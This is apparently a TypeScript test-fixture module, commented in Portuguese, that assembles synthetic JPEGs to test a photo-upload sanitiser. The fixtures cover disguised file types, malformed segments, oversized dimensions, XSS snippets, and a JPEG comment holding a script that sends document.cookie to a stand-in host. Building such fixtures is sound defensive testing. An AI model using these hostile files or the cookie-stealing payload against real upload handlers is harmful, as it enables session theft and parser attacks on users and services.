// Fotos JPEG SINTÉTICAS montadas em bytes, para os testes, a CLI (roteiros: o papel do celular) e os ataques da
// frente M. Nada de arquivo de imagem, foto da internet ou pacote gerador. A imagem é cinza e decodificável: tabelas
// de Huffman com um único código, e cada bloco 8×8 com DC = 0 e fim de bloco logo em seguida (2 bits por bloco).
// Os metadados (EXIF com GPS, XMP, ICC…) são inventados e existem só para provar que o tratamento os remove.
import type { DetalheFoto, ErroFoto, MotivoFoto } from './jpeg.ts'

export const MARCADOR = {
  SOF0: 0xc0,
  SOF2: 0xc2,
  DHT: 0xc4,
  RST0: 0xd0,
  SOI: 0xd8,
  EOI: 0xd9,
  SOS: 0xda,
  DQT: 0xdb,
  DRI: 0xdd,
  APP0: 0xe0,
  APP1: 0xe1,
  APP2: 0xe2,
  APP13: 0xed,
  APP14: 0xee,
  APP15: 0xef,
  COM: 0xfe,
} as const

type Bytes = Uint8Array | readonly number[] | string

const utf8 = new TextEncoder()

function paraBytes(conteudo: Bytes): Uint8Array {
  if (typeof conteudo === 'string') return utf8.encode(conteudo)
  return conteudo instanceof Uint8Array ? conteudo : Uint8Array.from(conteudo)
}

export function concatenar(...partes: readonly Bytes[]): Uint8Array {
  const convertidas = partes.map(paraBytes)
  const total = convertidas.reduce((soma, p) => soma + p.length, 0)
  const saida = new Uint8Array(total)
  let pos = 0
  for (const p of convertidas) {
    saida.set(p, pos)
    pos += p.length
  }
  return saida
}

/** Marcador sem tamanho (`FF xx`): SOI, EOI, RSTn. */
export function marcador(codigo: number): Uint8Array {
  return Uint8Array.of(0xff, codigo)
}

/** Segmento com tamanho (`FF xx` + 2 bytes big-endian que contam a si mesmos + conteúdo). */
export function segmento(codigo: number, conteudo: Bytes = []): Uint8Array {
  const corpo = paraBytes(conteudo)
  const tamanho = corpo.length + 2
  if (tamanho > 0xffff) throw new RangeError('segmento JPEG passa de 65.535 bytes')
  return concatenar([0xff, codigo, tamanho >> 8, tamanho & 0xff], corpo)
}

/** SOI + partes + EOI. */
export function montarJpeg(partes: readonly Bytes[]): Uint8Array {
  return concatenar(marcador(MARCADOR.SOI), ...partes, marcador(MARCADOR.EOI))
}

export function app0Jfif(): Uint8Array {
  // "JFIF\0", versão 1.01, sem unidade, densidade 1×1, sem miniatura.
  return segmento(MARCADOR.APP0, concatenar('JFIF\0', [1, 1, 0, 0, 1, 0, 1, 0, 0]))
}

export function app14Adobe(): Uint8Array {
  // "Adobe", versão 100, flags 0 e 0, transformação 0 (nenhuma).
  return segmento(MARCADOR.APP14, concatenar('Adobe', [0, 100, 0, 0, 0, 0, 0]))
}

/** Coordenadas inventadas que o teste procura no arquivo final: 12°34'56" S. */
export const GPS_SINTETICO = Uint8Array.of(0, 0, 0, 12, 0, 0, 0, 1, 0, 0, 0, 34, 0, 0, 0, 1, 0, 0, 0, 56, 0, 0, 0, 1)

const u16 = (n: number): number[] => [(n >> 8) & 0xff, n & 0xff]
const u32 = (n: number): number[] => [(n >>> 24) & 0xff, (n >> 16) & 0xff, (n >> 8) & 0xff, n & 0xff]

/** APP1 com EXIF (TIFF big-endian): IFD0 com o ponteiro do GPS; IFD do GPS com latitude e hemisfério. */
export function app1ExifComGps(): Uint8Array {
  return segmento(MARCADOR.APP1, concatenar('Exif\0\0', tiffComGps()))
}

/**
 * APP1 com EXIF (GPS) e a miniatura que as câmeras embutem: um JPEG inteiro (SOI, SOF de 160 × 120, EOI) dentro do
 * segmento. Quem procura marcador por varredura, em vez de pular pelo tamanho, acha o EOI ou o SOF da miniatura.
 */
export function app1ExifComMiniatura(): Uint8Array {
  return segmento(MARCADOR.APP1, concatenar('Exif\0\0', tiffComGps(), jpegMinimo({ largura: 160, altura: 120 })))
}

function tiffComGps(): Uint8Array {
  return concatenar(
    'MM',
    u16(42),
    u32(8),
    // IFD0 (offset 8): 1 entrada, GPSInfo (0x8825, LONG) → IFD do GPS no offset 26.
    u16(1),
    u16(0x8825),
    u16(4),
    u32(1),
    u32(26),
    u32(0),
    // IFD do GPS (offset 26): GPSLatitudeRef = "S" e GPSLatitude (3 RATIONAL no offset 56).
    u16(2),
    u16(0x0001),
    u16(2),
    u32(2),
    ['S'.charCodeAt(0), 0, 0, 0],
    u16(0x0002),
    u16(5),
    u32(3),
    u32(56),
    u32(0),
    GPS_SINTETICO,
  )
}

export function app1Xmp(): Uint8Array {
  return segmento(
    MARCADOR.APP1,
    'http://ns.adobe.com/xap/1.0/\0<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF><rdf:Description ' +
      'exif:GPSLatitude="12,34.93S" exif:GPSLongitude="56,7.89W"/></rdf:RDF></x:xmpmeta>',
  )
}

export function app2Icc(): Uint8Array {
  return segmento(MARCADOR.APP2, concatenar('ICC_PROFILE\0', [1, 1], 'perfil-de-cor-inventado'))
}

export function app13Photoshop(): Uint8Array {
  return segmento(MARCADOR.APP13, concatenar('Photoshop 3.0\0', '8BIM', [4, 4, 0, 0, 0, 0, 0, 0]))
}

export function app15(): Uint8Array {
  return segmento(MARCADOR.APP15, 'aplicativo-inventado')
}

export function comentario(texto: string): Uint8Array {
  return segmento(MARCADOR.COM, texto)
}

/** Tabela de quantização 0, 8 bits, toda com 1. */
export function dqt(): Uint8Array {
  return segmento(MARCADOR.DQT, concatenar([0x00], new Array<number>(64).fill(1)))
}

export interface OpcoesSof {
  /** Padrão SOF0 (baseline); SOF2 = progressivo. */
  readonly codigo?: number
}

/** Quadro com 1 componente (cinza), amostragem 1×1, tabela de quantização 0. */
export function sof(largura: number, altura: number, opcoes: OpcoesSof = {}): Uint8Array {
  return segmento(opcoes.codigo ?? MARCADOR.SOF0, [
    8,
    altura >> 8,
    altura & 0xff,
    largura >> 8,
    largura & 0xff,
    1,
    1,
    0x11,
    0,
  ])
}

/** Tabelas DC 0 e AC 0 com um único código de 1 bit cada: categoria 0 (DC) e fim de bloco (AC). */
export function dht(): Uint8Array {
  const umCodigo = [1, ...new Array<number>(15).fill(0), 0x00]
  return segmento(MARCADOR.DHT, [0x00, ...umCodigo, 0x10, ...umCodigo])
}

/** Varredura do componente 1 com as tabelas 0, coeficientes 0 a 63. */
export function sos(): Uint8Array {
  return segmento(MARCADOR.SOS, [1, 1, 0x00, 0, 63, 0])
}

/** Dados comprimidos de uma imagem cinza lisa: 2 bits zero por bloco 8×8, completados com bits 1. */
export function dadosCinza(largura: number, altura: number): Uint8Array {
  const bits = 2 * Math.ceil(largura / 8) * Math.ceil(altura / 8)
  const dados = new Uint8Array(Math.ceil(bits / 8))
  const sobra = bits % 8
  if (sobra !== 0) dados[dados.length - 1] = (1 << (8 - sobra)) - 1
  return dados
}

export interface Dimensoes {
  readonly largura?: number
  readonly altura?: number
}

/** O menor JPEG decodificável: SOI, APP0, DQT, SOF0, DHT, SOS, dados, EOI. */
export function jpegMinimo(dimensoes: Dimensoes = {}): Uint8Array {
  const largura = dimensoes.largura ?? 64
  const altura = dimensoes.altura ?? 48
  return montarJpeg([app0Jfif(), dqt(), sof(largura, altura), dht(), sos(), dadosCinza(largura, altura)])
}

/** Bytes colados depois do EOI pelos testes e ataques: HTML e o começo de um ZIP. */
export const LIXO_DEPOIS_DO_EOI = concatenar('<html><script>alert(1)</script></html>', [0x50, 0x4b, 0x03, 0x04, 0x14])

/**
 * Foto de cupom para os roteiros (S03-03): metadados de todo tipo (EXIF com GPS, XMP, ICC, Photoshop, APP15, COM),
 * APP14 (fica) e lixo depois do EOI. Tratada, deve ficar igual a `fotoCupomSinteticaLimpa()`.
 */
export function fotoCupomSintetica(dimensoes: Dimensoes = {}): Uint8Array {
  const largura = dimensoes.largura ?? 600
  const altura = dimensoes.altura ?? 1200
  return concatenar(
    montarJpeg([
      app0Jfif(),
      app1ExifComGps(),
      app1Xmp(),
      app2Icc(),
      app13Photoshop(),
      comentario('cupom-sintetico-vai-de-baly'),
      app14Adobe(),
      app15(),
      dqt(),
      sof(largura, altura),
      dht(),
      sos(),
      dadosCinza(largura, altura),
    ]),
    LIXO_DEPOIS_DO_EOI,
  )
}

/** O que `fotoCupomSintetica()` deve virar depois do tratamento: só APP0, APP14 e os segmentos da imagem. */
export function fotoCupomSinteticaLimpa(dimensoes: Dimensoes = {}): Uint8Array {
  const largura = dimensoes.largura ?? 600
  const altura = dimensoes.altura ?? 1200
  return montarJpeg([app0Jfif(), app14Adobe(), dqt(), sof(largura, altura), dht(), sos(), dadosCinza(largura, altura)])
}

export interface ArquivoHostil {
  readonly descricao: string
  /** O que o tratamento deve responder (código do contrato). */
  readonly erro: ErroFoto
  readonly bytes: () => Uint8Array
}

const imagem = (largura = 64, altura = 48): Uint8Array[] => [
  dqt(),
  sof(largura, altura),
  dht(),
  sos(),
  dadosCinza(largura, altura),
]

/**
 * Arquivos que o tratamento recusa (S03-V4, V5 e V7; ataques de foto da frente M). Cada um traz o código esperado.
 * Os limpáveis (metadados, lixo depois do EOI) não estão aqui: passam, sem o que foi removido.
 */
export const ARQUIVOS_HOSTIS = {
  png: {
    descricao: 'PNG renomeado para .jpg',
    erro: 'foto_tipo_invalido',
    bytes: () =>
      concatenar([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 13], 'IHDR', new Array<number>(17).fill(0)),
  },
  svg: {
    descricao: 'SVG com script renomeado para .jpg',
    erro: 'foto_tipo_invalido',
    bytes: () => utf8.encode('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'),
  },
  pdf: {
    descricao: 'PDF renomeado para .jpg',
    erro: 'foto_tipo_invalido',
    bytes: () => utf8.encode('%PDF-1.7\n1 0 obj\n<<>>\nendobj\n%%EOF\n'),
  },
  texto: {
    descricao: 'texto renomeado para .jpg',
    erro: 'foto_tipo_invalido',
    bytes: () => utf8.encode('isto não é uma foto de cupom\n'),
  },
  gif: {
    descricao: 'GIF renomeado para .jpg',
    erro: 'foto_tipo_invalido',
    bytes: () => concatenar('GIF89a', [1, 0, 1, 0, 0, 0, 0], ';'),
  },
  heic: {
    descricao: 'HEIC renomeado para .jpg',
    erro: 'foto_tipo_invalido',
    bytes: () => concatenar([0, 0, 0, 0x18], 'ftypheic', [0, 0, 0, 0], 'mif1heic'),
  },
  vazio: { descricao: 'arquivo vazio', erro: 'foto_tipo_invalido', bytes: () => new Uint8Array(0) },
  soSoi: { descricao: 'só o SOI', erro: 'foto_tipo_invalido', bytes: () => marcador(MARCADOR.SOI) },
  ladoGrande: {
    descricao: 'SOF com 3.000 × 2.000 px',
    erro: 'foto_grande',
    bytes: () => jpegMinimo({ largura: 3000, altura: 2000 }),
  },
  semSof: {
    descricao: 'sem SOF nem varredura',
    erro: 'foto_corrompida',
    bytes: () => montarJpeg([app0Jfif(), dqt(), dht()]),
  },
  sosAntesDoSof: {
    descricao: 'varredura antes do SOF',
    erro: 'foto_corrompida',
    bytes: () => montarJpeg([app0Jfif(), dqt(), dht(), sos(), dadosCinza(64, 48), sof(64, 48)]),
  },
  semVarredura: {
    descricao: 'SOF sem varredura (sem dados da imagem)',
    erro: 'foto_corrompida',
    bytes: () => montarJpeg([app0Jfif(), dqt(), sof(64, 48), dht()]),
  },
  doisSof: {
    descricao: 'dois SOF',
    erro: 'foto_corrompida',
    bytes: () => montarJpeg([app0Jfif(), sof(64, 48), ...imagem()]),
  },
  sofDepoisDoSos: {
    descricao: 'SOF depois da varredura',
    erro: 'foto_corrompida',
    bytes: () => montarJpeg([app0Jfif(), ...imagem(), sof(64, 48)]),
  },
  ladoZero: {
    descricao: 'SOF com altura 0',
    erro: 'foto_corrompida',
    bytes: () => montarJpeg([app0Jfif(), ...imagem(64, 0)]),
  },
  sofTamanhoErrado: {
    descricao: 'SOF com tamanho que não bate com o número de componentes',
    erro: 'foto_corrompida',
    bytes: () =>
      montarJpeg([
        app0Jfif(),
        dqt(),
        segmento(MARCADOR.SOF0, [8, 0, 48, 0, 64, 1, 1, 0x11, 0, 0, 0, 0]),
        dht(),
        sos(),
        dadosCinza(64, 48),
      ]),
  },
  sofSemComponentes: {
    descricao: 'SOF com 0 componentes (o tamanho 8 bate, mas não há imagem)',
    erro: 'foto_corrompida',
    bytes: () =>
      montarJpeg([app0Jfif(), dqt(), segmento(MARCADOR.SOF0, [8, 0, 48, 0, 64, 0]), dht(), sos(), dadosCinza(64, 48)]),
  },
  truncado: {
    descricao: 'cortado no meio dos dados (sem EOI)',
    erro: 'foto_corrompida',
    bytes: () => {
      const inteiro = jpegMinimo({ largura: 640, altura: 480 })
      return inteiro.slice(0, inteiro.length - 100)
    },
  },
  truncadoNoSegmento: {
    descricao: 'cortado no meio da tabela de quantização',
    erro: 'foto_corrompida',
    bytes: () => concatenar(marcador(MARCADOR.SOI), app0Jfif(), dqt().slice(0, 20)),
  },
  semEoi: { descricao: 'sem EOI', erro: 'foto_corrompida', bytes: () => jpegMinimo().slice(0, -2) },
  segmentoTamanho0: {
    descricao: 'segmento com tamanho 0',
    erro: 'foto_corrompida',
    bytes: () => montarJpeg([[0xff, MARCADOR.APP0, 0, 0], ...imagem()]),
  },
  segmentoTamanho1: {
    descricao: 'segmento com tamanho 1',
    erro: 'foto_corrompida',
    bytes: () => montarJpeg([[0xff, MARCADOR.COM, 0, 1], ...imagem()]),
  },
  segmentoAlemDoFim: {
    descricao: 'segmento com tamanho além do fim do arquivo',
    erro: 'foto_corrompida',
    bytes: () => concatenar(marcador(MARCADOR.SOI), [0xff, MARCADOR.APP1, 0xff, 0xff], 'Exif\0\0curto'),
  },
  rstForaDosDados: {
    descricao: 'RST0 entre segmentos (fora dos dados)',
    erro: 'foto_corrompida',
    bytes: () => montarJpeg([app0Jfif(), marcador(MARCADOR.RST0), ...imagem()]),
  },
  segundoSoi: {
    descricao: 'segundo SOI (dois arquivos colados)',
    erro: 'foto_corrompida',
    bytes: () => montarJpeg([app0Jfif(), marcador(MARCADOR.SOI), ...imagem()]),
  },
  marcadorTem: {
    descricao: 'marcador TEM (FF 01) entre segmentos',
    erro: 'foto_corrompida',
    bytes: () => montarJpeg([app0Jfif(), marcador(0x01), ...imagem()]),
  },
  marcadorReservado: {
    descricao: 'segmento de marcador reservado (FF 02) com conteúdo arbitrário',
    erro: 'foto_corrompida',
    bytes: () => montarJpeg([app0Jfif(), segmento(0x02, '<html>'), ...imagem()]),
  },
  marcadorJpgN: {
    descricao: 'segmento de extensão JPGn (FF F0) com conteúdo arbitrário',
    erro: 'foto_corrompida',
    bytes: () => montarJpeg([app0Jfif(), segmento(0xf0, '<html>'), ...imagem()]),
  },
  lixoAntesDoMarcador: {
    descricao: 'byte solto entre segmentos',
    erro: 'foto_corrompida',
    bytes: () => montarJpeg([app0Jfif(), [0x00], ...imagem()]),
  },
} as const satisfies Readonly<Record<string, ArquivoHostil>>

/** Bytes FF de preenchimento, que o JPEG admite antes de qualquer marcador. */
export function preenchimento(quantidade: number): Uint8Array {
  return new Uint8Array(quantidade).fill(0xff)
}

export interface ArquivoHostilDetalhado extends ArquivoHostil {
  /** O motivo do `reject_upload` e onde a leitura para: a recusa tem de ser pelo motivo certo. */
  readonly motivo: MotivoFoto
  readonly detalhe: DetalheFoto
}

const corrompido = (descricao: string, detalhe: DetalheFoto, bytes: () => Uint8Array): ArquivoHostilDetalhado => ({
  descricao,
  erro: 'foto_corrompida',
  motivo: 'photo_unprocessable',
  detalhe,
  bytes,
})
const ladoGrande = (largura: number, altura: number): ArquivoHostilDetalhado => ({
  descricao: `SOF com ${String(largura)} × ${String(altura)} px`,
  erro: 'foto_grande',
  motivo: 'photo_too_many_pixels',
  detalhe: 'lado_grande',
  bytes: () => montarJpeg([app0Jfif(), dqt(), sof(largura, altura), dht(), sos(), dadosCinza(64, 48)]),
})
const naoJpeg = (descricao: string, bytes: () => Uint8Array): ArquivoHostilDetalhado => ({
  descricao,
  erro: 'foto_tipo_invalido',
  motivo: 'photo_not_jpeg',
  detalhe: 'assinatura',
  bytes,
})

/**
 * Mais arquivos recusados (Dia 5; plano §6, item 8), com o motivo e o ponto exato da recusa. Fora do `ARQUIVOS_HOSTIS`
 * para não mudar os cenários que a frente M conta no `ataque foto`.
 */
export const MAIS_ARQUIVOS_HOSTIS = {
  truncadoNoSof: corrompido('cortado no meio do SOF', 'segmento_tamanho', () =>
    concatenar(marcador(MARCADOR.SOI), app0Jfif(), dqt(), sof(64, 48).slice(0, 8)),
  ),
  truncadoNoTamanho: corrompido('cortado no meio do tamanho de um segmento', 'truncado', () =>
    concatenar(marcador(MARCADOR.SOI), app0Jfif(), [0xff, MARCADOR.DQT, 0x00]),
  ),
  truncadoNoMarcador: corrompido('cortado logo depois de um FF', 'truncado', () =>
    concatenar(marcador(MARCADOR.SOI), app0Jfif(), [0xff]),
  ),
  tabelaAlemDoFim: corrompido('tabela de quantização com 65.535 bytes declarados', 'segmento_tamanho', () =>
    concatenar(marcador(MARCADOR.SOI), app0Jfif(), [0xff, MARCADOR.DQT, 0xff, 0xff], new Uint8Array(100)),
  ),
  varreduraAlemDoFim: corrompido('cabeçalho da varredura além do fim', 'segmento_tamanho', () =>
    concatenar(marcador(MARCADOR.SOI), app0Jfif(), dqt(), sof(64, 48), dht(), [0xff, MARCADOR.SOS, 0x10, 0, 1, 1, 0]),
  ),
  sofTamanho0: corrompido('SOF com tamanho 0', 'segmento_tamanho', () =>
    montarJpeg([app0Jfif(), dqt(), [0xff, MARCADOR.SOF0, 0, 0], dht(), sos(), dadosCinza(64, 48)]),
  ),
  larguraZero: corrompido('SOF com largura 0', 'lado_zero', () => montarJpeg([app0Jfif(), ...imagem(0, 48)])),
  ladosZero: corrompido('SOF com 0 × 0 px', 'lado_zero', () => montarJpeg([app0Jfif(), ...imagem(0, 0)])),
  zeroEMaximo: corrompido('SOF com largura 0 e altura 65.535', 'lado_zero', () =>
    montarJpeg([app0Jfif(), dqt(), sof(0, 65535), dht(), sos(), dadosCinza(64, 48)]),
  ),
  larguraMaxima: ladoGrande(65535, 48),
  alturaMaxima: ladoGrande(64, 65535),
  trintaMil: ladoGrande(30000, 30000),
  doisSoiNoInicio: corrompido('dois SOI seguidos no começo', 'marcador_invalido', () =>
    concatenar(marcador(MARCADOR.SOI), jpegMinimo()),
  ),
  soiNosDados: corrompido('SOI no meio dos dados comprimidos', 'marcador_invalido', () =>
    montarJpeg([app0Jfif(), dqt(), sof(64, 48), dht(), sos(), [0x12, 0xff, MARCADOR.SOI, 0x34]]),
  ),
  sof0ESof2: corrompido('dois SOF de tipos diferentes (SOF0 e SOF2)', 'dois_sof', () =>
    montarJpeg([app0Jfif(), dqt(), sof(64, 48), sof(64, 48, { codigo: MARCADOR.SOF2 }), dht(), sos()]),
  ),
  preenchimentoSemMarcador: corrompido('10.000 bytes FF no fim, sem marcador', 'truncado', () =>
    concatenar(marcador(MARCADOR.SOI), app0Jfif(), preenchimento(10_000)),
  ),
  pngTrintaMil: naoJpeg('PNG de 30.000 × 30.000 px renomeado para .jpg', () =>
    concatenar(
      [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a],
      u32(13),
      'IHDR',
      u32(30000),
      u32(30000),
      [8, 2, 0, 0, 0],
    ),
  ),
  pdfComAssinaturaJpeg: corrompido('PDF depois de FF D8 FF', 'marcador_invalido', () =>
    concatenar([0xff, MARCADOR.SOI, 0xff], '%PDF-1.7\n1 0 obj\n<<>>\nendobj\n%%EOF\n'),
  ),
  svgComAssinaturaJpeg: corrompido('SVG com script depois de FF D8 FF', 'marcador_invalido', () =>
    concatenar([0xff, MARCADOR.SOI, 0xff], '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>'),
  ),
  cincoMb: {
    descricao: 'JPEG válido completado com zeros até 5 MB',
    erro: 'foto_grande',
    motivo: 'photo_too_big',
    detalhe: 'arquivo_grande',
    bytes: () => concatenar(jpegMinimo(), new Uint8Array(5 * 1024 * 1024)),
  },
} as const satisfies Readonly<Record<string, ArquivoHostilDetalhado>>

export interface FotoLimpavel {
  readonly descricao: string
  readonly bytes: () => Uint8Array
  /** O arquivo final esperado: só APP0, APP14 e os segmentos da imagem, cortado no EOI. */
  readonly limpa: () => Uint8Array
  readonly removidos: number
}

const limpaDe =
  (...metadados: Bytes[]): FotoLimpavel['bytes'] =>
  () =>
    montarJpeg([app0Jfif(), ...metadados, ...imagem(600, 1200)])

/** Arquivos hostis que passam, limpos (Dia 5; plano §6, item 8): o tratamento remove ou corta, e o resto fica igual. */
export const FOTOS_LIMPAVEIS = {
  exifComGps: { descricao: 'APP1 EXIF com GPS', bytes: limpaDe(app1ExifComGps()), limpa: limpaDe(), removidos: 1 },
  exifComMiniatura: {
    descricao: 'APP1 EXIF com GPS e uma miniatura JPEG inteira dentro',
    bytes: limpaDe(app1ExifComMiniatura()),
    limpa: limpaDe(),
    removidos: 1,
  },
  xmp: { descricao: 'APP1 XMP com GPS', bytes: limpaDe(app1Xmp()), limpa: limpaDe(), removidos: 1 },
  comentarioComScript: {
    descricao: 'comentário (COM) com script',
    bytes: limpaDe(comentario('<script>fetch("https://x.test/?c="+document.cookie)</script>')),
    limpa: limpaDe(),
    removidos: 1,
  },
  comentarioComMarcadores: {
    descricao: 'comentário com EOI, SOI e APP1 falsos dentro',
    bytes: limpaDe(
      segmento(MARCADOR.COM, concatenar([0xff, MARCADOR.EOI], '<html>', [0xff, MARCADOR.SOI, 0xff, 0xe1])),
    ),
    limpa: limpaDe(),
    removidos: 1,
  },
  pdfDepoisDoEoi: {
    descricao: 'PDF colado depois do EOI',
    bytes: () => concatenar(jpegMinimo(), '%PDF-1.7\n1 0 obj\n<<>>\nendobj\n%%EOF\n'),
    limpa: () => jpegMinimo(),
    removidos: 0,
  },
  preenchimentoAntesDeMetadado: {
    descricao: '5.000 bytes FF antes de um comentário (saem com ele)',
    bytes: () =>
      concatenar(
        marcador(MARCADOR.SOI),
        app0Jfif(),
        preenchimento(5000),
        comentario('x'),
        ...imagem(),
        marcador(MARCADOR.EOI),
      ),
    limpa: () => jpegMinimo(),
    removidos: 1,
  },
  preenchimentoAntesDaImagem: {
    descricao: '5.000 bytes FF antes do APP0 e antes do EOI (ficam: são JPEG válido)',
    bytes: () =>
      concatenar(
        marcador(MARCADOR.SOI),
        preenchimento(5000),
        app0Jfif(),
        ...imagem(),
        preenchimento(5000),
        marcador(MARCADOR.EOI),
      ),
    limpa: () =>
      concatenar(
        marcador(MARCADOR.SOI),
        preenchimento(5000),
        app0Jfif(),
        ...imagem(),
        preenchimento(5000),
        marcador(MARCADOR.EOI),
      ),
    removidos: 0,
  },
  progressivo: {
    descricao: 'JPEG progressivo (SOF2, três varreduras)',
    bytes: () =>
      montarJpeg([
        app0Jfif(),
        dqt(),
        sof(1024, 768, { codigo: MARCADOR.SOF2 }),
        dht(),
        sos(),
        [1, 2, 3],
        dht(),
        sos(),
        [4, 0xff, 0, 5],
        sos(),
        [6],
      ]),
    limpa: () =>
      montarJpeg([
        app0Jfif(),
        dqt(),
        sof(1024, 768, { codigo: MARCADOR.SOF2 }),
        dht(),
        sos(),
        [1, 2, 3],
        dht(),
        sos(),
        [4, 0xff, 0, 5],
        sos(),
        [6],
      ]),
    removidos: 0,
  },
} as const satisfies Readonly<Record<string, FotoLimpavel>>
